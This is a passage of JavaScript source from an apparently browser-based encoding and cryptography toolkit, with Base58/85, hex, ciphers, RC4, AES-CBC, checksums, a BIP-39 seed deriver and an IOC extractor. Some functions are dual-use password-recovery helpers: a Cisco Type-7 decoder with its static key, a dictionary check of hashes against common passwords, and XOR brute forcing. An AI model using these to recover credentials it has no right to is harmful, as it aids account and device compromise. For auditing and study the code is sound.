        for (let i = 0; i < bytes.length && bytes[i] === 0; i += 1) out += '1';
        for (let i = digits.length - 1; i >= 0; i -= 1) out += B58_ALPHA[digits[i]];
        return out;
      },
      b58dec(s) {
        const str = String(s).trim();
        if (!str) return '';
        const bytes = [0];
        for (let i = 0; i < str.length; i += 1) {
          const v = B58_ALPHA.indexOf(str[i]);
          if (v < 0) throw new Error('Invalid Base58 character.');
          let carry = v;
          for (let j = 0; j < bytes.length; j += 1) {
            carry += bytes[j] * 58;
            bytes[j] = carry & 0xff;
            carry >>= 8;
          }
          while (carry > 0) { bytes.push(carry & 0xff); carry >>= 8; }
        }
        for (let i = 0; i < str.length && str[i] === '1'; i += 1) bytes.push(0);
        return new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(bytes.reverse()));
      },
      txt2hex(s) {
        return Array.from(new TextEncoder().encode(String(s))).map((b) => b.toString(16).padStart(2, '0')).join(' ');
      },
      hex2txt(s) {
        const clean = String(s).replace(/0x/gi, '').replace(/[^0-9a-f]/gi, '');
        if (clean.length < 2 || clean.length % 2 !== 0) throw new Error('Even number of hex digits required.');
        const arr = new Uint8Array(clean.length / 2);
        for (let i = 0; i < clean.length; i += 2) arr[i / 2] = parseInt(clean.slice(i, i + 2), 16);
        return new TextDecoder('utf-8', { fatal: false }).decode(arr);
      },
      txt2bin(s) {
        return Array.from(new TextEncoder().encode(String(s))).map((b) => b.toString(2).padStart(8, '0')).join(' ');
      },
      bin2txt(s) {
        const octs = String(s).trim().split(/\s+/).filter((b) => /^[01]{8}$/.test(b));
        if (!octs.length) throw new Error('8-bit binary octets required.');
        return octs.map((b) => String.fromCharCode(parseInt(b, 2))).join('');
      },
      txt2dec(s) {
        return [...String(s)].map((c) => c.charCodeAt(0)).join(' ');
      },
      dec2txt(s) {
        const nums = String(s).trim().split(/[\s,]+/).filter((n) => /^\d{1,3}$/.test(n)).map(Number);
        if (!nums.length) throw new Error('Decimal ASCII codes required (e.g. 72 105).');
        return nums.map((n) => String.fromCharCode(n)).join('');
      },
      oct2txt(s) {
        const nums = String(s).trim().split(/[\s,\\]+/).filter((n) => /^[0-7]{2,3}$/.test(n));
        if (!nums.length) throw new Error('Octal codes required (e.g. 110 151).');
        return nums.map((n) => String.fromCharCode(parseInt(n, 8))).join('');
      },
      urlencode(s) { return encodeURIComponent(String(s)); },
      urldec(s) { return decodeURIComponent(String(s)); },
      htmlenc(s) {
        return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');
      },
      htmldec(s) {
        return String(s)
          .replace(/&#x([0-9a-f]+);/gi, (_, h) => String.fromCharCode(parseInt(h, 16)))
          .replace(/&#(\d+);/g, (_, d) => String.fromCharCode(Number(d)))
          .replace(/&quot;/g, '"').replace(/&#39;|&apos;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
      },
      unidec(s) {
        return String(s).replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)))
          .replace(/\\x([0-9a-fA-F]{2})/g, (_, h) => String.fromCharCode(parseInt(h, 16)));
      },
      rot13(s) { return FS_CODEC.caesar(s, 13); },
      rot5(s) {
        return String(s).replace(/[0-9]/g, (d) => String((Number(d) + 5) % 10));
      },
      rot18(s) { return FS_CODEC.rot5(FS_CODEC.rot13(s)); },
      rot47(s) {
        return [...String(s)].map((c) => {
          const code = c.charCodeAt(0);
          return (code >= 33 && code <= 126) ? String.fromCharCode(33 + ((code - 33 + 47) % 94)) : c;
        }).join('');
      },
      b85enc(s) {
        const bytes = Array.from(new TextEncoder().encode(String(s)));
        let out = '';
        for (let i = 0; i < bytes.length; i += 4) {
          const chunk = bytes.slice(i, i + 4);
          const pad = 4 - chunk.length;
          while (chunk.length < 4) chunk.push(0);
          let num = (((chunk[0] << 24) >>> 0) + (chunk[1] << 16) + (chunk[2] << 8) + chunk[3]) >>> 0;
          if (num === 0 && pad === 0) { out += 'z'; continue; }
          const chars = new Array(5);
          for (let j = 4; j >= 0; j -= 1) { chars[j] = String.fromCharCode((num % 85) + 33); num = Math.floor(num / 85); }
          out += chars.slice(0, 5 - pad).join('');
        }
        return out;
      },
      b85dec(s) {
        const clean = String(s).trim().replace(/^<~|~>$/g, '').replace(/\s+/g, '').replace(/z/g, '!!!!!');
        const out = [];
        for (let i = 0; i < clean.length; i += 5) {
          const chunk = clean.slice(i, i + 5);
          const pad = 5 - chunk.length;
          const padded = chunk + 'u'.repeat(pad);
          let num = 0;
          for (let j = 0; j < 5; j += 1) {
            const c = padded.charCodeAt(j) - 33;
            if (c < 0 || c > 84) throw new Error('Invalid ASCII85 / Base85 character.');
            num = num * 85 + c;
          }
          const b = [(num >>> 24) & 0xff, (num >>> 16) & 0xff, (num >>> 8) & 0xff, num & 0xff];
          for (let k = 0; k < 4 - pad; k += 1) out.push(b[k]);
        }
        return new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(out));
      },
      txt2oct(s) {
        return Array.from(new TextEncoder().encode(String(s))).map((b) => b.toString(8).padStart(3, '0')).join(' ');
      },
      unienc(s) {
        return [...String(s)].map((c) => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0')).join('');
      },
      a1z26Enc(s) {
        return String(s).toUpperCase().split(/\s+/).map((w) => [...w].map((c) => (c >= 'A' && c <= 'Z') ? String(c.charCodeAt(0) - 64) : c).join('-')).join(' ');
      },
      a1z26Dec(s) {
        return String(s).trim().split(/\s+/).map((w) => w.split(/[-,_]+/).map((tok) => {
          const n = Number(tok);
          return (Number.isInteger(n) && n >= 1 && n <= 26) ? String.fromCharCode(64 + n) : tok;
        }).join('')).join(' ');
      },
      beaufort(s, key) {
        const kClean = String(key || '').toUpperCase().replace(/[^A-Z]/g, '');
        if (!kClean) throw new Error('Alphabetic Beaufort key required.');
        let ki = 0;
        return String(s).replace(/[a-zA-Z]/g, (c) => {
          const base = c <= 'Z' ? 65 : 97;
          const kVal = kClean.charCodeAt(ki % kClean.length) - 65;
          ki += 1;
          return String.fromCharCode(((kVal - (c.charCodeAt(0) - base) + 26) % 26) + base);
        });
      },
      affine(s, keyStr, decrypt) {
        const parts = String(keyStr || '5,8').split(/[\s,:]+/).map(Number);
        const a = parts[0] || 5; const b = Number.isFinite(parts[1]) ? parts[1] : 8;
        let aInv = -1;
        for (let x = 1; x < 26; x += 1) { if ((a * x) % 26 === 1) { aInv = x; break; } }
        if (aInv < 0) throw new Error(`Key "a" (${a}) must be coprime with 26 (e.g. 5,8 or 7,3).`);
        return String(s).replace(/[a-zA-Z]/g, (c) => {
          const base = c <= 'Z' ? 65 : 97;
          const v = c.charCodeAt(0) - base;
          const res = decrypt ? (((aInv * (v - b)) % 26) + 26) % 26 : ((a * v + b) % 26 + 26) % 26;
          return String.fromCharCode(base + res);
        });
      },
      railFenceEnc(s, railsRaw) {
        const rails = Math.max(2, Math.min(12, Number(railsRaw) || 3));
        const rows = Array.from({ length: rails }, () => '');
        let r = 0; let dir = 1;
        for (const ch of String(s)) {
          rows[r] += ch;
          if (r === 0) dir = 1; else if (r === rails - 1) dir = -1;
          r += dir;
        }
        return rows.join('');
      },
      railFenceDec(s, railsRaw) {
        const str = String(s);
        const rails = Math.max(2, Math.min(12, Number(railsRaw) || 3));
        const n = str.length;
        const pattern = [];
        let r = 0; let dir = 1;
        for (let i = 0; i < n; i += 1) {
          pattern.push(r);
          if (r === 0) dir = 1; else if (r === rails - 1) dir = -1;
          r += dir;
        }
        const counts = new Array(rails).fill(0);
        pattern.forEach((p) => { counts[p] += 1; });
        const slices = [];
        let idx = 0;
        for (let k = 0; k < rails; k += 1) { slices.push(str.slice(idx, idx + counts[k])); idx += counts[k]; }
        const ptr = new Array(rails).fill(0);
        return pattern.map((p) => slices[p][ptr[p]++] || '').join('');
      },
      baconEnc(s) {
        return [...String(s).toUpperCase()].map((c) => {
          if (c < 'A' || c > 'Z') return c === ' ' ? '/' : '';
          const v = c.charCodeAt(0) - 65;
          return v.toString(2).padStart(5, '0').replace(/0/g, 'A').replace(/1/g, 'B');
        }).filter(Boolean).join(' ');
      },
      baconDec(s) {
        return String(s).trim().split(/\s*\/\s*/).map((w) =>
          (w.toUpperCase().replace(/[^AB]/g, '').match(/.{5}/g) || []).map((g) => {
            const v = parseInt(g.replace(/A/g, '0').replace(/B/g, '1'), 2);
            return v < 26 ? String.fromCharCode(65 + v) : '?';
          }).join('')
        ).join(' ');
      },
      polybiusEnc(s) {
        const grid = 'ABCDEFGHIKLMNOPQRSTUVWXYZ';
        return [...String(s).toUpperCase().replace(/J/g, 'I')].map((c) => {
          const i = grid.indexOf(c);
          return i >= 0 ? `${Math.floor(i / 5) + 1}${(i % 5) + 1}` : (c === ' ' ? '/' : '');
        }).filter(Boolean).join(' ');
      },
      polybiusDec(s) {
        const grid = 'ABCDEFGHIKLMNOPQRSTUVWXYZ';
        return String(s).trim().split(/\s*\/\s*/).map((w) =>
          (w.replace(/[^1-5]/g, '').match(/\d\d/g) || []).map((pair) => {
            const idx = (Number(pair[0]) - 1) * 5 + (Number(pair[1]) - 1);
            return grid[idx] || '?';
          }).join('')
        ).join(' ');
      },
      rc4(keyStr, payloadRaw) {
        if (!keyStr) throw new Error('RC4 key required in Key field.');
        const keyBytes = Array.from(new TextEncoder().encode(String(keyStr)));
        const hexOnly = String(payloadRaw).replace(/0x/gi, '').replace(/[^0-9a-f]/gi, '');
        const looksHex = /^[0-9a-f\s:x]+$/i.test(String(payloadRaw).trim()) && hexOnly.length >= 2 && hexOnly.length % 2 === 0;
        const dataBytes = looksHex
          ? Array.from({ length: hexOnly.length / 2 }, (_, i) => parseInt(hexOnly.slice(i * 2, i * 2 + 2), 16))
          : Array.from(new TextEncoder().encode(String(payloadRaw)));
        const S = Array.from({ length: 256 }, (_, i) => i);
        let j = 0;
        for (let i = 0; i < 256; i += 1) {
          j = (j + S[i] + keyBytes[i % keyBytes.length]) & 255;
          const t = S[i]; S[i] = S[j]; S[j] = t;
        }
        let i = 0; j = 0;
        const out = dataBytes.map((b) => {
          i = (i + 1) & 255; j = (j + S[i]) & 255;
          const t = S[i]; S[i] = S[j]; S[j] = t;
          return b ^ S[(S[i] + S[j]) & 255];
        });
        return {
          text: new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(out)),
          hex: out.map((b) => b.toString(16).padStart(2, '0')).join(' ')
        };
      },
      xorBrute(payloadRaw) {
        const hexOnly = String(payloadRaw).replace(/0x/gi, '').replace(/[^0-9a-f]/gi, '');
        const looksHex = /^[0-9a-f\s:x]+$/i.test(String(payloadRaw).trim()) && hexOnly.length >= 2 && hexOnly.length % 2 === 0;
        const dataBytes = looksHex
          ? Array.from({ length: hexOnly.length / 2 }, (_, i) => parseInt(hexOnly.slice(i * 2, i * 2 + 2), 16))
          : Array.from(new TextEncoder().encode(String(payloadRaw)));
        const scored = [];
        for (let k = 0; k < 256; k += 1) {
          let txt = ''; let score = 0;
          for (const b of dataBytes) {
            const c = b ^ k;
            if (c < 32 || c > 126) { score -= 5; txt += '.'; }
            else {
              const ch = String.fromCharCode(c);
              txt += ch;
              if (/[etaoinshrdluETAOINSHRD ]/.test(ch)) score += 3;
              else if (/[a-zA-Z0-9_{}:\/.-]/.test(ch)) score += 1.5;
            }
          }
          scored.push({ k, score, txt });
        }
        scored.sort((a, b) => b.score - a.score);
        return scored.slice(0, 12).map((r) => `KEY 0x${r.k.toString(16).padStart(2, '0').toUpperCase()} (${String(r.k).padStart(3)}): ${r.txt}`).join('\n');
      },
      cisco7Dec(s) {
        const key = 'tfd;kfoA,.iyewrkldJKDHSUBsgvca69834ncxv9873254k;fg87';
        const clean = String(s).trim().replace(/\s+/g, '');
        if (!/^\d{2}[0-9a-fA-F]{2,}$/.test(clean) || clean.length % 2 !== 0) {
          throw new Error('Expected Cisco Type-7 hex string (e.g. 0822455D0A16).');
        }
        let seed = parseInt(clean.slice(0, 2), 10);
        let out = '';
        for (let i = 2; i < clean.length; i += 2) {
          out += String.fromCharCode(parseInt(clean.slice(i, i + 2), 16) ^ key.charCodeAt(seed % key.length));
          seed += 1;
        }
        return out;
      },
      crc32Hex(s) {
        const bytes = new TextEncoder().encode(String(s));
        let crc = 0xffffffff;
        for (const b of bytes) {
          crc ^= b;
          for (let j = 0; j < 8; j += 1) crc = (crc >>> 1) ^ (0xedb88320 & -(crc & 1));
        }
        return ((crc ^ 0xffffffff) >>> 0).toString(16).padStart(8, '0');
      },
      fnv1aHex(s) {
        const bytes = new TextEncoder().encode(String(s));
        let h = 0x811c9dc5;
        for (const b of bytes) { h ^= b; h = Math.imul(h, 0x01000193) >>> 0; }
        return h.toString(16).padStart(8, '0');
      },
      adler32Hex(s) {
        const bytes = new TextEncoder().encode(String(s));
        let a = 1; let b = 0;
        for (const x of bytes) { a = (a + x) % 65521; b = (b + a) % 65521; }
        return (((b << 16) | a) >>> 0).toString(16).padStart(8, '0');
      },
      hashIdentify(raw) {
        const s = String(raw || '').trim();
        const matches = [];
        if (/^\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}$/.test(s)) matches.push('bcrypt (Blowfish Modular Crypt — Adaptive Salt)');
        if (/^\$argon2(i|d|id)\$/i.test(s)) matches.push('Argon2 / Argon2id (Memory-Hard Modern Password Hash)');
        if (/^\$scrypt\$|^scrypt:/i.test(s)) matches.push('scrypt Key Derivation / Password Hash');
        if (/^\$6\$/.test(s)) matches.push('Linux SHA-512 crypt (/etc/shadow $6$)');
        if (/^\$5\$/.test(s)) matches.push('Linux SHA-256 crypt (/etc/shadow $5$)');
        if (/^\$1\$/.test(s)) matches.push('Legacy MD5 crypt (/etc/shadow $1$ — WEAK)');
        if (/^pbkdf2_sha256\$/i.test(s)) matches.push('Django PBKDF2-SHA256 Hash');
        if (/^\*[0-9a-fA-F]{40}$/.test(s)) matches.push('MySQL 4.1+/5.x Double-SHA1 Hash');
        if (/^[0-9a-fA-F]{32}$/.test(s)) matches.push('MD5 (128-bit) OR Windows NTLM / MD4 Digest');
        if (/^[0-9a-fA-F]{40}$/.test(s)) matches.push('SHA-1 (160-bit) OR RIPEMD-160 Digest');
        if (/^[0-9a-fA-F]{56}$/.test(s)) matches.push('SHA-224 / SHA3-224 (224-bit) Digest');
        if (/^[0-9a-fA-F]{64}$/.test(s)) matches.push('SHA-256 / SHA3-256 / BLAKE2s / HMAC-SHA256 (256-bit)');
        if (/^[0-9a-fA-F]{96}$/.test(s)) matches.push('SHA-384 / SHA3-384 (384-bit) Digest');
        if (/^[0-9a-fA-F]{128}$/.test(s)) matches.push('SHA-512 / SHA3-512 / Whirlpool / BLAKE2b (512-bit)');
        if (/^[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]*$/.test(s)) matches.push('JSON Web Token (JWT) — run "jwtdec"');
        if (/^[0-9a-f]{8}-[0-9a-f]{4}-[1-8][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i.test(s)) matches.push('RFC 4122 / 9562 UUID — run "serial"');
        if (/^FSGCM1:/i.test(s)) matches.push('TerminalDeck AES-256-GCM Encrypted Envelope — run "aes-dec"');
        if (/^0[0-9][0-9a-fA-F]{4,}$/.test(s) && s.length % 2 === 0) matches.push('Possible Cisco Type-7 Obfuscated Password — run "cisco7"');
        if (/^[a-z]+(?:\s+[a-z]+){11,23}$/i.test(s)) matches.push('Possible BIP-39 Mnemonic Seed Phrase (12–24 words) — run "bip39"');
        if (/^(?:postgres|postgresql|mysql|mariadb|mongodb|mongodb\+srv|redis|rediss|mssql|amqp):\/\//i.test(s)) matches.push('Database / Service Connection URI (DSN) — run "dbparse"');
        return `INPUT LENGTH : ${s.length} chars (${s.length * 4} hex bits if hex)\nENTROPY      : ${FS_CODEC.shannonEntropy(s).toFixed(3)} bits/char\nDETECTED     :\n${matches.length ? matches.map((m) => `  • ${m}`).join('\n') : '  • Unclassified / Custom format — try "autodecode" or "entropy"!'}\nNOTE         : Cryptographic hashes (SHA-256/bcrypt/Argon2) are mathematically one-way; use "hash-verify" to audit candidate passphrases offline.`;
      },
      shannonEntropy(s) {
        const str = String(s || '');
        if (!str.length) return 0;
        const freq = new Map();
        for (const c of str) freq.set(c, (freq.get(c) || 0) + 1);
        let ent = 0;
        freq.forEach((n) => { const p = n / str.length; ent -= p * Math.log2(p); });
        return ent;
      },
      async gzipCompressB64(s) {
        if (typeof CompressionStream === 'undefined') throw new Error('Browser CompressionStream unavailable.');
        const cs = new CompressionStream('gzip');
        const w = cs.writable.getWriter();
        w.write(new TextEncoder().encode(String(s)));
        w.close();
        const buf = new Uint8Array(await new Response(cs.readable).arrayBuffer());
        let bin = ''; buf.forEach((b) => { bin += String.fromCharCode(b); });
        return global.btoa(bin);
      },
      async gzipDecompressB64(b64Str) {
        if (typeof DecompressionStream === 'undefined') throw new Error('Browser DecompressionStream unavailable.');
        const raw = global.atob(String(b64Str).replace(/\s+/g, ''));
        const bytes = Uint8Array.from(raw, (c) => c.charCodeAt(0));
        const ds = new DecompressionStream('gzip');
        const w = ds.writable.getWriter();
        w.write(bytes);
        w.close();
        return new TextDecoder().decode(await new Response(ds.readable).arrayBuffer());
      },
      async aesCbcEnc(pass, plain) {
        const enc = new TextEncoder();
        const salt = global.crypto.getRandomValues(new Uint8Array(16));
        const iv = global.crypto.getRandomValues(new Uint8Array(16));
        const bk = await global.crypto.subtle.importKey('raw', enc.encode(String(pass)), 'PBKDF2', false, ['deriveKey']);
        const ak = await global.crypto.subtle.deriveKey({ name: 'PBKDF2', salt, iterations: 100000, hash: 'SHA-256' }, bk, { name: 'AES-CBC', length: 256 }, false, ['encrypt']);
        const ct = new Uint8Array(await global.crypto.subtle.encrypt({ name: 'AES-CBC', iv }, ak, enc.encode(String(plain))));
        const packed = new Uint8Array(32 + ct.length);
        packed.set(salt, 0); packed.set(iv, 16); packed.set(ct, 32);
        let bin = ''; packed.forEach((b) => { bin += String.fromCharCode(b); });
        return `FSCBC1:${global.btoa(bin)}`;
      },
      async aesCbcDec(pass, packedStr) {
        const clean = String(packedStr).trim().replace(/^FSCBC1:/i, '');
        const bytes = Uint8Array.from(global.atob(clean), (c) => c.charCodeAt(0));
        if (bytes.length < 48) throw new Error('Invalid AES-256-CBC payload (expected FSCBC1:<base64>).');
        const salt = bytes.slice(0, 16); const iv = bytes.slice(16, 32); const ct = bytes.slice(32);
        const enc = new TextEncoder();
        const bk = await global.crypto.subtle.importKey('raw', enc.encode(String(pass)), 'PBKDF2', false, ['deriveKey']);
        const ak = await global.crypto.subtle.deriveKey({ name: 'PBKDF2', salt, iterations: 100000, hash: 'SHA-256' }, bk, { name: 'AES-CBC', length: 256 }, false, ['decrypt']);
        const pt = await global.crypto.subtle.decrypt({ name: 'AES-CBC', iv }, ak, ct);
        return new TextDecoder().decode(pt);
      },
      async hmacSha512(keyStr, msgStr) {
        const enc = new TextEncoder();
        const k = await global.crypto.subtle.importKey('raw', enc.encode(String(keyStr)), { name: 'HMAC', hash: 'SHA-512' }, false, ['sign']);
        const sig = await global.crypto.subtle.sign('HMAC', k, enc.encode(String(msgStr)));
        return Array.from(new Uint8Array(sig)).map((b) => b.toString(16).padStart(2, '0')).join('');
      },
      async bip39Inspect(mnemonicRaw, passphrase) {
        const words = String(mnemonicRaw || '').trim().toLowerCase().split(/\s+/).filter(Boolean);
        const validLens = [12, 15, 18, 21, 24];
        const norm = words.join(' ');
        const enc = new TextEncoder();
        const bk = await global.crypto.subtle.importKey('raw', enc.encode(norm.normalize('NFKD')), 'PBKDF2', false, ['deriveBits']);
        const salt = enc.encode(('mnemonic' + String(passphrase || '')).normalize('NFKD'));
        const bits = await global.crypto.subtle.deriveBits({ name: 'PBKDF2', salt, iterations: 2048, hash: 'SHA-512' }, bk, 512);
        const seedHex = Array.from(new Uint8Array(bits)).map((b) => b.toString(16).padStart(2, '0')).join('');
        const entBits = validLens.includes(words.length) ? (words.length / 3) * 32 : 0;
        return [
          '=== [BIP-39 MNEMONIC SEED INSPECTOR — 100% OFFLINE PBKDF2-HMAC-SHA512] ===',
          `WORD COUNT   : ${words.length} (${validLens.includes(words.length) ? `VALID BIP-39 LENGTH • ${entBits}-bit Entropy` : 'NON-STANDARD LENGTH — expected 12, 15, 18, 21, or 24 words'})`,
          `PASSPHRASE   : ${passphrase ? '[CUSTOM BIP-39 PASSPHRASE APPLIED]' : '(None — standard empty salt)'}`,
          `DERIVED SEED : ${seedHex}`,
          'OPSEC NOTICE : Computed strictly locally via browser Web Crypto (0 network requests). Never paste live wallet seeds online!'
        ].join('\n');
      },
      async hashVerifyCandidates(targetHashRaw, candidatesRaw) {
        const target = String(targetHashRaw || '').trim().toLowerCase();
        if (!/^[0-9a-f]{32}$|^[0-9a-f]{40}$|^[0-9a-f]{64}$|^[0-9a-f]{96}$|^[0-9a-f]{128}$/.test(target)) {
          throw new Error('Input must be a hex MD5 (32), SHA-1 (40), SHA-256 (64), SHA-384 (96), or SHA-512 (128) digest.');
        }
        const defaults = ['password', 'admin', '123456', 'cyberdeck', 'whitehat', 'security', 'root', 'qwerty', 'letmein', 'welcome', 'changeme', 'futuristicsoftwares'];
        const userList = String(candidatesRaw || '').split(/[\r\n,;]+/).map((x) => x.trim()).filter(Boolean);
        const pool = [...new Set([...userList, ...defaults])].slice(0, 500);
        const algMap = { 32: 'MD5', 40: 'SHA-1', 64: 'SHA-256', 96: 'SHA-384', 128: 'SHA-512' };
        const alg = algMap[target.length];
        for (const cand of pool) {
          let hexVal = '';
          if (alg === 'MD5') hexVal = md5HexPure(cand);
          else {
            const buf = await global.crypto.subtle.digest(alg, new TextEncoder().encode(cand));
            hexVal = Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
          }
          if (hexVal === target) {
            return `[✓ MATCH FOUND // ${alg}]\n  TARGET DIGEST : ${target}\n  PLAIN MATCH   : "${cand}"\n  AUDIT ADVICE  : Weak/dictionary secret matched immediately! Replace with a 16+ char random secret & Argon2id/bcrypt.`;
          }
        }
        return `[○ NO MATCH IN ${pool.length} CANDIDATES // ${alg}]\n  TARGET DIGEST : ${target}\n  TIP           : Supply custom comma-separated test candidates in the Key field to audit your own password policy offline.`;
      },
      dbDsnParse(raw) {
        const s = String(raw || '').trim();
        const lines = ['=== [DATABASE CONNECTION STRING / DSN SECURITY AUDITOR] ==='];
        try {
          if (/^[a-z][a-z0-9+.-]*:\/\//i.test(s)) {
            const u = new URL(s);
            const hasTls = /sslmode=(require|verify-ca|verify-full)|ssl=true|tls=true/i.test(u.search) || /^(rediss|mongodb\+srv):/i.test(u.protocol);
            lines.push(`ENGINE   : ${u.protocol.replace(/:$/, '').toUpperCase()}`);
            lines.push(`HOST/PORT: ${u.hostname}${u.port ? `:${u.port}` : ' (default port)'}`);
            lines.push(`DATABASE : ${u.pathname.replace(/^\//, '') || '(default)'}`);
            lines.push(`USERNAME : ${decodeURIComponent(u.username || '(none)')}`);
            lines.push(`PASSWORD : ${u.password ? `[PRESENT — ${u.password.length} chars — WARNING: NEVER HARDCODE IN GIT!]` : '(none)'}`);
            lines.push(`TLS/SSL  : ${hasTls ? '✓ ENCRYPTED TRANSPORT DETECTED' : '⚠ NO TLS FLAG DETECTED — Add ?sslmode=verify-full or ?tls=true!'}`);
            if (u.search) lines.push(`PARAMS   : ${u.search}`);
            return lines.join('\n');
          }
        } catch (_e) { /* fall through to key=value DSN */ }
        const kvs = s.split(';').map((p) => p.trim()).filter(Boolean);
        kvs.forEach((p) => {
          const [k, ...v] = p.split('=');
          const val = v.join('=');
          lines.push(`  ${(k || '').trim().padEnd(16)}: ${/pass|pwd|secret|key/i.test(k) ? `[SENSITIVE — ${val.length} chars]` : val}`);
        });
        return lines.join('\n');
      },
      serialInspect(raw) {
        const s = String(raw || '').trim();
        const out = ['=== [SERIAL / UUID / ULID / TIMESTAMP / LUHN INSPECTOR] ==='];
        if (/^[0-9a-f]{8}-[0-9a-f]{4}-([1-8])[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i.test(s)) {
          const ver = s[14];
          out.push(`FORMAT   : UUID v${ver} (RFC 4122/9562)`);
          if (ver === '7') {
            const ms = parseInt(s.replace(/-/g, '').slice(0, 12), 16);
            out.push(`UUIDv7 TS: ${new Date(ms).toISOString()}`);
          }
        }
        if (/^[0-9A-HJKMNP-TV-Z]{26}$/i.test(s)) {
          const CROCK = '0123456789ABCDEFGHJKMNPQRSTVWXYZ';
          let ms = 0;
          for (const ch of s.slice(0, 10).toUpperCase()) ms = ms * 32 + CROCK.indexOf(ch);
          out.push(`FORMAT   : ULID (26-char Crockford Base32)`);
          out.push(`ULID TS  : ${new Date(ms).toISOString()}`);
        }
        if (/^\d{10}$/.test(s)) out.push(`UNIX SEC : ${new Date(Number(s) * 1000).toISOString()}`);
        if (/^\d{13}$/.test(s)) out.push(`UNIX MS  : ${new Date(Number(s)).toISOString()}`);
        if (/^\d{17,18}$/.test(s)) {
          const winMs = Math.floor(Number(BigInt(s) / 10000n) - 11644473600000);
          if (winMs > 0) out.push(`FILETIME : ${new Date(winMs).toISOString()} (Windows NT/AD Epoch)`);
        }
        const digits = s.replace(/[\s-]/g, '');
        if (/^\d{8,24}$/.test(digits)) {
          let sum = 0; let dbl = false;
          for (let i = digits.length - 1; i >= 0; i -= 1) {
            let d = Number(digits[i]);
            if (dbl) { d *= 2; if (d > 9) d -= 9; }
            sum += d; dbl = !dbl;
          }
          out.push(`LUHN CHK : ${sum % 10 === 0 ? '✓ VALID CHECKSUM (Mod-10 Pass)' : '✗ INVALID CHECKSUM'} (${digits.length} digits)`);
        }
        out.push(`ENTROPY  : ${FS_CODEC.shannonEntropy(s).toFixed(3)} bits/char • Length: ${s.length}`);
        return out.join('\n');
      },
      extractIocs(raw) {
        const s = String(raw || '');
        const uniq = (re) => [...new Set(s.match(re) || [])];
        const ips = uniq(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g);
        const urls = uniq(/https?:\/\/[^\s"'<>]+/gi);
        const emails = uniq(/[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,12}/gi);
        const cves = uniq(/CVE-\d{4}-\d{4,7}/gi);
        const sha256s = uniq(/\b[0-9a-f]{64}\b/gi);
        const md5s = uniq(/\b[0-9a-f]{32}\b/gi);
        return [
          '=== [FORENSIC IOC & ARTIFACT EXTRACTOR — OFFLINE] ===',
          `IPv4 (${ips.length})    : ${ips.join(', ') || 'None'}`,
          `URLs (${urls.length})    : ${urls.join(', ') || 'None'}`,
          `Emails (${emails.length})  : ${emails.join(', ') || 'None'}`,
          `CVEs (${cves.length})    : ${cves.join(', ') || 'None'}`,
          `SHA-256 (${sha256s.length}) : ${sha256s.join(', ') || 'None'}`,
          `MD5 (${md5s.length})     : ${md5s.join(', ') || 'None'}`
        ].join('\n');
      },
      caesar(s, shift) {
        const n = ((Number(shift || 0) % 26) + 26) % 26;
        return String(s).replace(/[a-zA-Z]/g, (c) => {
          const base = c <= 'Z' ? 65 : 97;
          return String.fromCharCode(((c.charCodeAt(0) - base + n) % 26) + base);
        });
      },
      caesarBrute(s) {
        const out = [];
        for (let sh = 1; sh <= 25; sh += 1) {
          out.push(`SHIFT -${String(sh).padStart(2, '0')} (+${String(26 - sh).padStart(2, '0')}): ${FS_CODEC.caesar(s, -sh)}`);
        }
        return out.join('\n');
      },
      atbash(s) {
        return String(s).replace(/[a-zA-Z]/g, (c) => {
          const base = c <= 'Z' ? 65 : 97;
          return String.fromCharCode(base + (25 - (c.charCodeAt(0) - base)));
        });
      },
      vigenere(s, key, decrypt) {
        const kClean = String(key || '').toUpperCase().replace(/[^A-Z]/g, '');
        if (!kClean) throw new Error('Alphabetic Vigenere key required (e.g. CYBER).');
        let ki = 0;
        return String(s).replace(/[a-zA-Z]/g, (c) => {
          const base = c <= 'Z' ? 65 : 97;
          const kShift = kClean.charCodeAt(ki % kClean.length) - 65;
          ki += 1;
          const delta = decrypt ? (26 - kShift) : kShift;
          return String.fromCharCode(((c.charCodeAt(0) - base + delta) % 26) + base);
        });
      },
      morseEnc(s) {
        return String(s).toUpperCase().split(/\s+/).map((w) => [...w].map((c) => MORSE_MAP[c] || c).join(' ')).join(' / ');
      },
      morseDec(s) {
        return String(s).trim().split(/\s*\/\s*|\s{3,}/).map((w) => w.trim().split(/\s+/).map((code) => MORSE_REV[code] || code).join('')).join(' ');
      },
      rev(s) { return [...String(s)].reverse().join(''); },
      xorDecrypt(keyRaw, payloadRaw) {
        const kStr = String(keyRaw || '').trim();
        if (!kStr) throw new Error('Provide hex byte (0x2A) or repeating ASCII key (e.g. KEY).');
        const keyBytes = /^0x[0-9a-f]{1,2}$/i.test(kStr)
          ? [parseInt(kStr, 16) & 0xff]
          : Array.from(new TextEncoder().encode(kStr));
        const hexOnly = String(payloadRaw).replace(/0x/gi, '').replace(/[^0-9a-f]/gi, '');
        const looksHex = /^[0-9a-f\s:x]+$/i.test(String(payloadRaw).trim()) && hexOnly.length >= 2 && hexOnly.length % 2 === 0;
        const dataBytes = looksHex
          ? Array.from({ length: hexOnly.length / 2 }, (_, i) => parseInt(hexOnly.slice(i * 2, i * 2 + 2), 16))
          : Array.from(new TextEncoder().encode(String(payloadRaw)));
        const outBytes = dataBytes.map((b, i) => b ^ keyBytes[i % keyBytes.length]);
        return {
          text: new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(outBytes)),
          hex: outBytes.map((b) => b.toString(16).padStart(2, '0')).join(' ')
        };
      },
      jwtdec(tok) {
        const segs = String(tok).trim().split('.');
        if (segs.length < 2) throw new Error('JWT must contain header.payload[.sig]');
